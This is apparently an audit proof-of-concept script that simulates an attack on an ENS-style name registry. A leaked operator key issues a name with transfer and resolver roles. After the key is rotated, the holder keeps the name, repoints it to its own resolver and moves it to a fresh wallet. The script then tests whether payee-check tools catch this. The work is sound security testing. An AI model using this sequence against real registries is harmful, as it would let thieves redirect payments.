// E1: the everyday key issues a name WITH token roles (the register call lets any registrar pass a roleBitmap).
// After one hour, the holder can move the name to any wallet and repoint it, with no new registration,
// so the new wallet is payable at once. Survives rotating the everyday key.
import { pub, as, warp, b, NET, OPS, ADMIN, id, regAbi, resAbi, tokenAbi, ZERO, ALL_ROLES, dnsEncode, deployResolver, far } from './lib.mjs'
import { check } from '../../ens/check.mjs'
import { liteCheck } from './lite.mjs'
const T = '0x7777777777777777777777777777777777777771'   // thief's first wallet
const Y = '0x7777777777777777777777777777777777777772'   // a wallet never issued anything
const CAN_TRANSFER = (1n << 28n) << 128n, SET_RESOLVER = 1n << 24n
const short = r => ({ listed: r.listed, name: r.name, reason: r.reason, age: r.checked?.find(c => c.name === `sleeper.${b.brand}`)?.age_seconds })
console.log('E1 start block', await pub.getBlockNumber())
await as(OPS, { address: b.registry, abi: regAbi, functionName: 'register', args: ['sleeper', T, ZERO, b.resolver, CAN_TRANSFER | SET_RESOLVER, await far()] }, 'everyday key registers sleeper -> T WITH transfer + set-resolver roles')
await as(OPS, { address: b.resolver, abi: resAbi, functionName: 'setAddress', args: [dnsEncode(`sleeper.${b.brand}`), 60n, T] }, 'everyday key points sleeper at T')
const st0 = await pub.readContract({ address: b.registry, abi: regAbi, functionName: 'getState', args: [id('sleeper')] })
console.log('  roles(sleeper, T) =', (await pub.readContract({ address: b.registry, abi: tokenAbi, functionName: 'roles', args: [id('sleeper'), T] })).toString(16))
await warp(3700)
console.log('after one hour, check(T):', JSON.stringify(short(await check(T))))
// The brand finds the leak and rotates the everyday key (removes its roles). It does not notice sleeper.
await as(ADMIN, { address: b.registry, abi: regAbi, functionName: 'revokeRootRoles', args: [ALL_ROLES, OPS] }, 'admin strips every role from the everyday key on the registry')
await as(ADMIN, { address: b.resolver, abi: resAbi, functionName: 'revokeRootRoles', args: [ALL_ROLES, OPS] }, 'admin strips every role from the everyday key on the resolver')
// Now the thief moves the payee to a fresh wallet Y with no new registration and no key.
const resY = await deployResolver(T, 0xabcdefn)
await as(T, { address: resY, abi: resAbi, functionName: 'setAddress', args: [dnsEncode(`sleeper.${b.brand}`), 60n, Y] }, "thief writes sleeper -> Y on the thief's own resolver")
await as(T, { address: b.registry, abi: regAbi, functionName: 'setResolver', args: [id('sleeper'), resY] }, 'thief (name holder) points sleeper at its own resolver')
await as(T, { address: b.registry, abi: tokenAbi, functionName: 'safeTransferFrom', args: [T, Y, st0.tokenId, 1n, '0x'] }, 'thief transfers the sleeper token to Y')
const st1 = await pub.readContract({ address: b.registry, abi: regAbi, functionName: 'getState', args: [id('sleeper')] })
console.log('  registry owner of sleeper now', st1.latestOwner, 'status', st1.status)
const r = await check(Y)
console.log('check.mjs on Y, seconds after the move:', JSON.stringify(short(r)))
console.log('ens-lite on Y:', JSON.stringify((({ listed, name, reason }) => ({ listed, name, reason }))(await liteCheck(b.brand, Y))))
